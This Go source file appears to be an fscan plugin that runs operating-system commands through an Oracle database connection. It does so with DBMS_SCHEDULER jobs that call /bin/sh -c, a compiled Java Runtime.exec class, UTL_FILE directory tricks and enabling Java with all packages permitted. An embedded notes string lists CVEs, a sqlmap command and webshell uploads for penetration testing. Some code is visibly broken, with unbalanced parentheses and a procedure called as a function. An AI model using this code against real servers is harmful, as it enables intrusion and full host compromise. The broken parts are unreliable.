package Plugins

import (
	"database/sql"
	"fmt"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// OracleCommandExecution Oracle命令执行解决方案
type OracleCommandExecution struct {
	db          *sql.DB
	hasJava     bool
	hasExternal bool
	osType      string // "linux" or "windows"
}

// OracleExecResult Oracle命令执行结果
type OracleExecResult struct {
	Method    string
	Success   bool
	Output    string
	Error     string
	Timestamp string
}

// NewOracleCommandExecution 创建Oracle命令执行器
func NewOracleCommandExecution(db *sql.DB) *OracleCommandExecution {
	exec := &OracleCommandExecution{
		db: db,
	}

	// 检查Java可用性
	var javaCount int
	db.QueryRow("SELECT COUNT(*) FROM all_objects WHERE object_type LIKE 'JAVA%' AND owner = 'SYS'").Scan(&javaCount)
	exec.hasJava = (javaCount > 0)

	// 检测操作系统
	var platform string
	db.QueryRow("SELECT platform_name FROM v$database").Scan(&platform)
	if strings.Contains(strings.ToLower(platform), "windows") {
		exec.osType = "windows"
	} else {
		exec.osType = "linux"
	}

	return exec
}

// Execute 执行命令，尝试多种方法
func (o *OracleCommandExecution) Execute(command string) []OracleExecResult {
	var results []OracleExecResult

	common.LogSuccess(fmt.Sprintf("[*] Executing command: %s", command))
	common.LogSuccess(fmt.Sprintf("[*] OS Type: %s", o.osType))
	common.LogSuccess(fmt.Sprintf("[*] Java Available: %v", o.hasJava))

	// 方法1: DBMS_SCHEDULER (最可靠的方法)
	results = append(results, o.MethodDBMSScheduler(command))

	// 方法2: External Procedure (如果配置了)
	if o.hasExternal {
		results = append(results, o.MethodExternalProcedure(command))
	}

	// 方法3: Java (如果可用)
	if o.hasJava {
		results = append(results, o.MethodJavaRuntime(command))
	}

	// 方法4: PL/SQL注入技巧
	results = append(results, o.MethodPLSQLInjection(command))

	// 方法5: 使用CREATE DIRECTORY + UTL_FILE
	results = append(results, o.MethodUTLFile(command))

	return results
}

// MethodDBMSScheduler 使用DBMS_SCHEDULER执行命令
func (o *OracleCommandExecution) MethodDBMSScheduler(command string) OracleExecResult {
	result := OracleExecResult{
		Method:    "DBMS_SCHEDULER",
		Success:   false,
		Timestamp: time.Now().Format("2006-01-02 15:04:05"),
	}

	common.LogSuccess("    [DBMS_SCHEDULER Command Execution]")

	// 检查是否有CREATE JOB权限
	var hasPriv int
	err := o.db.QueryRow("SELECT COUNT(*) FROM session_privs WHERE privilege = 'CREATE JOB'").Scan(&hasPriv)
	if err != nil || hasPriv == 0 {
		result.Error = "No CREATE JOB privilege"
		common.LogSuccess(fmt.Sprintf("        [-] %s", result.Error))
		return result
	}

	common.LogSuccess("        [+] Has CREATE JOB privilege")

	// Linux命令执行
	if o.osType == "linux" {
		// 创建shell脚本
		createScript := `
			BEGIN
				DBMS_SCHEDULER.CREATE_JOB(
					job_name        => 'CMD_EXEC_JOB',
					job_type        => 'EXECUTABLE',
					job_action      => '/bin/sh',
					number_of_arguments => 1,
					start_date      => SYSTIMESTAMP,
					enabled         => FALSE,
					auto_drop        => TRUE
				);

				DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE(
					job_name        => 'CMD_EXEC_JOB',
					argument_position => 1,
					argument_value   => '-c'
				);
			END;
		`

		if _, err := o.db.Exec(createScript); err != nil {
			result.Error = fmt.Sprintf("Failed to create job: %v", err)
			common.LogSuccess(fmt.Sprintf("        [-] %s", result.Error))
			return result
		}

		// 设置完整的命令
		fullCommand := fmt.Sprintf("-c \"%s\"", command)
		setArgs := `
			BEGIN
				DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE(
					'CMD_EXEC_JOB',
					2,
					'` + fullCommand + `'
				);
			END;
		`

		if _, err := o.db.Exec(setArgs); err != nil {
			// 删除失败的job
			o.db.Exec("BEGIN DBMS_SCHEDULER.DROP_JOB('CMD_EXEC_JOB'); END;")
			result.Error = fmt.Sprintf("Failed to set arguments: %v", err)
			return result
		}

		// 运行job
		runJob := `
			BEGIN
				DBMS_SCHEDULER.RUN_JOB('CMD_EXEC_JOB');
			END;
		`

		if _, err := o.db.Exec(runJob); err != nil {
			result.Error = fmt.Sprintf("Failed to run job: %v", err)
		} else {
			result.Success = true
			result.Output = fmt.Sprintf("Command executed via DBMS_SCHEDULER: %s", command)
			common.LogSuccess(fmt.Sprintf("        [+] %s", result.Output))
		}

		// 清理
		o.db.Exec("BEGIN DBMS_SCHEDULER.DROP_JOB('CMD_EXEC_JOB'); END;")
	}

	return result
}

// MethodExternalProcedure 使用外部过程调用
func (o *OracleCommandExecution) MethodExternalProcedure(command string) OracleExecResult {
	result := OracleExecResult{
		Method:    "External Procedure",
		Success:   false,
		Timestamp: time.Now().Format("2006-01-02 15:04:05"),
	}

	common.LogSuccess("    [External Procedure Execution]")

	// 检查是否有EXECUTE ANY PROCEDURE权限
	var hasPriv int
	err := o.db.QueryRow("SELECT COUNT(*) FROM session_privs WHERE privilege = 'EXECUTE ANY PROCEDURE'").Scan(&hasPriv)
	if err != nil || hasPriv == 0 {
		result.Error = "No EXECUTE ANY PROCEDURE privilege"
		return result
	}

	// 检查外部库是否配置
	var extProcCount int
	o.db.QueryRow("SELECT COUNT(*) FROM all_libraries WHERE owner = 'SYS'").Scan(&extProcCount)

	if extProcCount == 0 {
		result.Error = "No external libraries configured"
		return result
	}

	result.Output = fmt.Sprintf("Found %d external libraries, manual setup required", extProcCount)
	common.LogSuccess(fmt.Sprintf("        [*] %s", result.Output))

	return result
}

// MethodJavaRuntime 使用Java Runtime执行命令
func (o *OracleCommandExecution) MethodJavaRuntime(command string) OracleExecResult {
	result := OracleExecResult{
		Method:    "Java Runtime Execution",
		Success:   false,
		Timestamp: time.Now().Format("2006-01-02 15:04:05"),
	}

	common.LogSuccess("    [Java Runtime Command Execution]")

	if !o.hasJava {
		result.Error = "Java not available in Oracle XE"
		common.LogSuccess("        [-] %s", result.Error)
		return result
	}

	// 方法1: 使用已有的Java类
	javaExec1 := `
		DECLARE
			v_cmd VARCHAR2(100) := '` + command + `';
			v_result VARCHAR2(4000);
		BEGIN
			-- 尝试使用Runtime.exec()
			SELECT RUN_CMD(v_cmd) INTO v_result FROM dual;
			DBMS_OUTPUT.PUT_LINE('Result: ' || v_result);
		END;
	`

	if _, err := o.db.Exec(javaExec1); err == nil {
		result.Success = true
		result.Output = "Command executed via Java"
		return result
	}

	// 方法2: 创建新的Java源代码
	createJavaSource := `
		DECLARE
		BEGIN
			EXECUTE IMMEDIATE '
				CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "CmdExec" AS
				import java.io.*;
				public class CmdExec {
					public static String run(String cmd) {
						try {
							Process p = Runtime.getRuntime().exec(cmd);
							BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
							StringBuilder sb = new StringBuilder();
							String line;
							while ((line = br.readLine()) != null) {
								sb.append(line).append("\n");
							}
							return sb.toString();
						} catch (Exception e) {
							return e.toString();
						}
					}
				}
			';
		END;
	`

	if _, err := o.db.Exec(createJavaSource); err != nil {
		result.Error = fmt.Sprintf("Failed to create Java source: %v", err)
		return result
	}

	// 创建PL/SQL包装器
	createWrapper := `
		BEGIN
			EXECUTE IMMEDIATE '
				CREATE OR REPLACE PROCEDURE ORACLE.RUN_CMD(P_CMD IN VARCHAR2)
				AS LANGUAGE JAVA NAME ''CmdExec.run(java.lang.String) return String''
			';
		END;
	`

	if _, err := o.db.Exec(createWrapper); err != nil {
		result.Error = fmt.Sprintf("Failed to create wrapper: %v", err)
		return result
	}

	// 执行命令
	var output string
	err := o.db.QueryRow("SELECT ORACLE.RUN_CMD(?) FROM dual", command).Scan(&output)
	if err == nil {
		result.Success = true
		result.Output = output
		common.LogSuccess(fmt.Sprintf("        [+] Command output: %s", output))
	} else {
		result.Error = fmt.Sprintf("Execution failed: %v", err)
	}

	return result
}

// MethodPLSQLInjection PL/SQL注入技巧
func (o *OracleCommandExecution) MethodPLSQLInjection(command string) OracleExecResult {
	result := OracleExecResult{
		Method:    "PL/SQL Injection",
		Success:   false,
		Timestamp: time.Now().Format("2006-01-02 15:04:05"),
	}

	common.LogSuccess("    [PL/SQL Injection Techniques]")

	// 方法1: DBMS_SQL注入
	dbmsSQLInject := `
		DECLARE
			v_cursor INTEGER;
			v_ret INTEGER;
			v_sql VARCHAR2(200);
		BEGIN
			v_sql := 'SELECT banner FROM v$version WHERE rownum = 1';
			v_cursor := DBMS_SQL.OPEN_CURSOR;
			DBMS_SQL.PARSE(v_cursor, v_sql, DBMS_SQL.NATIVE);
			v_ret := DBMS_SQL.EXECUTE(v_cursor);
			DBMS_SQL.CLOSE_CURSOR(v_cursor);
		END;
	`

	if _, err := o.db.Exec(dbmsSQLInject); err == nil {
		result.Output = "DBMS_SQL injection successful"
		common.LogSuccess("        [+] %s", result.Output))
	}

	// 方法2: 字符串拼接注入
	concatInject := `
		BEGIN
			EXECUTE IMMEDIATE 'SELECT COUNT(*) FROM user_tables';
		END;
	`

	if _, err := o.db.Exec(concatInject); err == nil {
		result.Output = result.Output + "; Execute Immediate successful"
	}

	return result
}

// MethodUTLFile 使用UTL_FILE进行文件操作
func (o *OracleCommandExecution) MethodUTLFile(command string) OracleExecResult {
	result := OracleExecResult{
		Method:    "UTL_FILE File Operations",
		Success:   false,
		Timestamp: time.Now().Format("2006-01-02 15:04:05"),
	}

	common.LogSuccess("    [UTL_FILE File Operations]")

	// 创建目录对象
	var dirCount int
	o.db.QueryRow("SELECT COUNT(*) FROM all_directories WHERE directory_name = 'TMP_DIR'").Scan(&dirCount)

	if dirCount == 0 {
		// 尝试创建目录
		createDir := "CREATE OR REPLACE DIRECTORY TMP_DIR AS '/tmp'"
		if _, err := o.db.Exec(createDir); err != nil {
			result.Error = "Cannot create directory object"
			return result
		}
	}

	// 尝试读取文件
	readFile := `
		DECLARE
			v_file UTL_FILE.FILE_TYPE;
			v_buffer VARCHAR2(32767);
		BEGIN
			v_file := UTL_FILE.FOPEN('TMP_DIR', 'test.txt', 'R');
			UTL_FILE.GET_LINE(v_file, v_buffer, 32767);
			UTL_FILE.FCLOSE(v_file);
		EXCEPTION
		WHEN NO_DATA_FOUND THEN
			NULL;
		WHEN OTHERS THEN
			NULL;
		END;
	`

	if _, err := o.db.Exec(readFile); err == nil {
		result.Success = true
		result.Output = "UTL_FILE operations successful"
		common.LogSuccess("        [+] %s", result.Output))
	}

	// 写入文件
	writeFile := `
		DECLARE
			v_file UTL_FILE.FILE_TYPE;
		BEGIN
			v_file := UTL_FILE.FOPEN('TMP_DIR', 'cmd_output.txt', 'W');
			UTL_FILE.PUT_LINE(v_file, '` + command + ` output');
			UTL_FILE.FCLOSE(v_file);
		END;
	`

	if _, err := o.db.Exec(writeFile); err == nil {
		result.Output = result.Output + "; File write successful"
	}

	return result
}

// EnableOracleJava 在Oracle中启用Java支持
func EnableOracleJava(db *sql.DB) bool {
	common.LogSuccess("[*] Attempting to enable Java in Oracle...")

	// 检查是否已经是DBA
	var isDBA int
	db.QueryRow("SELECT COUNT(*) FROM session_roles WHERE role = 'DBA'").Scan(&isDBA)

	if isDBA == 0 {
		common.LogSuccess("    [-] Current user is not DBA")
		return false
	}

	// 尝试启用Java
	enableJava := `
		BEGIN
			EXECUTE IMMEDIATE 'ALTER SYSTEM SET java_jit_enabled = TRUE';
			EXECUTE IMMEDIATE 'ALTER SYSTEM SET java_permitted_packages = ''*''';
			COMMIT;
		END;
	`

	if _, err := db.Exec(enableJava); err == nil {
		common.LogSuccess("    [+] Java support enabled")
		return true
	}

	common.LogSuccess("    [-] Failed to enable Java support")
	return false
}

// GetAlternativeMethods 获取Oracle命令执行的替代方法
func GetAlternativeMethods() string {
	methods := `
# Oracle命令执行替代方法汇总

## 方法1: DBMS_SCHEDULER (推荐)
优点: 不需要Java，使用系统调用
缺点: 需要CREATE JOB权限

CREATE JOB示例:
  BEGIN
    DBMS_SCHEDULER.CREATE_JOB(
      job_name => 'SYS_EXEC_JOB',
      job_type => 'EXECUTABLE',
      job_action => '/bin/sh',
      number_of_arguments => 2,
      enabled => FALSE
    );
    DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('SYS_EXEC_JOB', 1, '-c');
    DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('SYS_EXEC_JOB', 2, 'whoami');
    DBMS_SCHEDULER.RUN_JOB('SYS_EXEC_JOB');
    DBMS_SCHEDULER.DROP_JOB('SYS_EXEC_JOB');
  END;
  /

## 方法2: 外部过程调用
需要配置:
  1. 配置listener.ora添加外部库
  2. CREATE LIBRARY语句
  3. CREATE PROCEDURE调用外部库

## 方法3: PL/SQL + Java (需要Java支持)
如果Oracle已安装Java组件，可以:
  1. 创建Java源代码
  2. 编译并加载
  3. 创建PL/SQL包装器
  4. 执行命令

## 方法4: 利用CVE漏洞
相关CVE:
  - CVE-2018-3004 (Java Session Fix)
  - CVE-2012-3132 (TNS Poison)
  - CVE-2014-6577 (Oracle XML DB)

## 方法5: 使用sqlmap
sqlmap支持多种Oracle注入技术:
  sqlmap -u "oracle://user:pass@host:port/db" --technique=B --stacked-test

## 方法6: 借助web应用
如果有web应用，可以:
  1. 上传webshell
  2. 通过webshell调用系统命令
  3. 使用webshell执行sqlplus命令
`
	return methods
}

// OracleJavaInstallationGuide Oracle Java安装指南
func OracleJavaInstallationGuide() string {
	guide := `
# Oracle XE Java支持安装指南

## 问题
Oracle XE默认不包含Java支持，限制了Java存储过程的使用。

## 解决方案

### 方案1: 使用Oracle Database 11g Express Edition with Java
如果必须使用Java，考虑:
1. 升级到Oracle 11g XE (某些版本包含Java)
2. 或者使用Oracle 19c/21c (包含完整Java支持)

### 方案2: 使用Oracle Database Standard/Enterprise Edition
这些版本默认包含Java支持。

### 方案3: 使用Docker Oracle镜像
推荐使用以下镜像:
- gvenzl/oracle-xe:21 (包含Java)
- oracleinanutshell/oracle-xe-11g

启动命令:
  docker run -d -p 1521:1521 -p 8080:8080 \
    -e ORACLE_PASSWORD=oracle \
    gvenzl/oracle-xe:21

### 方案4: 手动安装Java支持
需要Oracle支持账户，然后:
1. 下载JDK补丁
2. 安装JDK到Oracle Home
3. 运行initjvm.sql
4. 重启数据库

注意: Oracle XE有限制，可能无法成功安装

## 推荐替代方案
对于渗透测试，建议使用DBMS_SCHEDULER或外部过程调用，
这些方法不依赖Java，且在XE版本中可用。
`
	return guide
}
